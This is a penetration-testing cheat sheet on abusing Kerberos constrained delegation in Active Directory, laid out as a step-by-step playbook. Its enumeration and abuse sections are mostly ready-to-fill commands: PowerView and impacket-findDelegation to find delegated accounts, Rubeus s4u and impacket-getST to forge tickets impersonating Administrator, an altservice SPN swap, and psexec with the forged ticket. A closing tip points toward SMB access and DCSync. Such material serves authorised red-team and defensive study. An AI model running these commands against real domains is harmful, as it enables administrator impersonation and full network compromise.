# Constrained Delegation (KCD & S4U)

Constrained Delegation restricts delegation to specific SPNs listed in `msDS-AllowedToDelegateTo`. Using **S4U2Self** + **S4U2Proxy**, a compromised account with KCD can impersonate **any** non-protected user (e.g., `Administrator`) to those SPNs.

---

## Prerequisites
- Credentials (plaintext, NT hash, AES key, or TGT) for an account with `msDS-AllowedToDelegateTo` populated.
- If `TRUSTED_TO_AUTH_FOR_DELEGATION` (Protocol Transition) is set, S4U2Self produces a **forwardable** ticket directly.

---

## 1. Enumerate

{% tabs %}
{% tab title="Windows (PowerView / AD)" %}
```powershell
Get-DomainUser -TrustedToAuth | Select-Object samaccountname, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | Select-Object samaccountname, msds-allowedtodelegateto
Get-ADObject -LDAPFilter "(msDS-AllowedToDelegateTo=*)" -Properties msDS-AllowedToDelegateTo
```
{% endtab %}
{% tab title="Linux (ldapsearch / findDelegation)" %}
```bash
impacket-findDelegation <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
```
{% endtab %}
{% endtabs %}

---

## 2. Abuse (S4U2Self + S4U2Proxy)

{% tabs %}
{% tab title="Windows (Rubeus)" %}
```cmd
# S4U impersonating Administrator to the allowed SPN and injecting TGS
Rubeus.exe s4u /user:<DELEGATED_USER> /aes256:<AES256_KEY> /impersonateuser:Administrator /msdsspn:cifs/<TARGET> /ptt

# Altservice trick: swap SPN service class (e.g. cifs/http -> host/ldap) because service name isn't integrity-protected in the TGS!
Rubeus.exe s4u /user:<DELEGATED_USER> /aes256:<AES256_KEY> /impersonateuser:Administrator /msdsspn:time/<TARGET> /altservice:cifs,http,host /ptt
```
{% endtab %}
{% tab title="Linux (Impacket)" %}
```bash
impacket-getST -spn cifs/<TARGET> -impersonate Administrator -dc-ip <DC_IP> \
  <DOMAIN>/<DELEGATED_USER>:'<PASSWORD>'
# Or with AES key: -aesKey <AES256_KEY>
# Altservice swap: -altservice cifs/<TARGET>

export KRB5CCNAME=Administrator@cifs_<TARGET>@<DOMAIN>.ccache
impacket-psexec <DOMAIN>/Administrator@<TARGET> -k -no-pass
```
{% endtab %}
{% endtabs %}

{% hint style="info" %}
**`altservice` Trick:** The service class (e.g., `time/`, `http/`, `ldap/`) in a TGS is outside the encrypted service ticket body's PAC—if `time/<DC>` is delegated, you can often swap `/altservice:cifs` or `ldap` to gain SMB/DCSync!
{% endhint %}

